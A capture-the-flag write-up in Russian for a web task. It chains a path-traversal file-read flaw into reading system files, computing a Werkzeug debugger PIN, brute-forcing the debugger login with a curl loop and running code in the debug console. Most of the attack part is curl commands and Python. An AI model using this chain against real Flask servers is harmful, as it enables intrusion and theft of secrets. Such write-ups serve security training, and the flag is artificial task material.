```text
Описание
Новая образовательная платформа открыла набор на несколько онлайн-курсов. Посмотрите, что там предлагают.
```
# Разведка
Изучив сайт я заметил, что сайт может читать файлы по ручке:
```url
http://task.duckerz.ru:21045/preview?draft=courses/python101.md
```
Из этого можно сделать вывод, что тут может быть уязвимость LFI

# Проверка уязвимости
Для проверки уязвимости я решил попытаться прочитать файл etc/passwd
```url
http://task.duckerz.ru:21045/preview?draft=../../../../etc/passwd
```
##### Результат:

![](../../images/open_course_1.png)

В итоге уязвимость подтвердилась.
# Эксплуатация уязвимости и поиск флага
Посмотрим код web приложения:
```url
http://task.duckerz.ru:21045/preview?draft=../../../../app/app.py
```

![](../../images/open_course_2.png)
# Flag
```text
DUCKERZ{d3BU9_COn5o1E_gr4nT5_f1nAl_6rADe}
```


# Продолжение
Таск изменили и теперь в коде web приложения нету флага.
Теперь мы должны сломать приложение - открываем debugger:
```bash
curl -s 'http://task.duckerz.ru:21045/preview?draft=/no/such/file' -o err.html
```
В ответе — страница Werkzeug с формой PIN и `SECRET` (он же `s`-параметр): `4pxOHiiWiY1Sl1tsO21l`.
#### Собираем компоненты PIN через тот же `/preview`:
```bash
curl -s 'http://task.duckerz.ru:21045/preview?draft=/proc/sys/kernel/random/boot_id'
curl -s 'http://task.duckerz.ru:21045/preview?draft=/sys/class/net/eth0/address'
curl -s 'http://task.duckerz.ru:21045/preview?draft=/proc/self/cgroup'
curl -s 'http://task.duckerz.ru:21045/preview?draft=/etc/passwd'
```
Получаем:
- `boot_id` = `0bce1517-d450-42cb-b11c-bbbf7a3bfde1` (из `/etc/machine-id` контейнера нет, поэтому используется boot_id);
- MAC = `ea:67:1f:78:00:c0` → `257728630489280`;
- `/proc/self/cgroup` = `0::/` — нет `docker`/`kubepods`, cgroup-суффикс пустой;
- процесс работает от `web-app` (UID 1000).
#### Считаем PIN:
```python
import hashlib
h = hashlib.sha1()
for bit in ["web-app", "flask.app", "flask.app",
            "/usr/local/lib/python3.11/site-packages/flask/app.py",
            "257728630489280", "0bce1517-d450-42cb-b11c-bbbf7a3bfde1"]:
    h.update(bit.encode())
h.update(b"cookiesalt"); h.update(b"pinsalt")
pin = f"{int(h.hexdigest(), 16):09d}"[:9]   # 133178016
```
PIN = **`133178016`**.
#### Авторизация в debugger:
```bash
for pin in 133178016 107411261 727454579 682203241 226028195; do
  resp=$(curl -s -c /tmp/cj.txt -b /tmp/cj.txt \
    "http://task.duckerz.ru:21045/preview?__debugger__=yes&cmd=pinauth&pin=${pin}&s=4pxOHiiWiY1Sl1tsO21l")
  echo "$pin -> $resp"
  echo "$resp" | grep -q '"auth": true' && break
done
# 133178016 -> {"auth": true, "exhausted": false}
```
#### Получение флага:
```bash
curl -s -b /tmp/cj.txt \
  'http://task.duckerz.ru:21045/preview?__debugger__=yes&cmd=app.config%5B%22COURSE_PREVIEW_FLAG%22%5D&frm=0&s=4pxOHiiWiY1Sl1tsO21l'
```
Флаг тот же.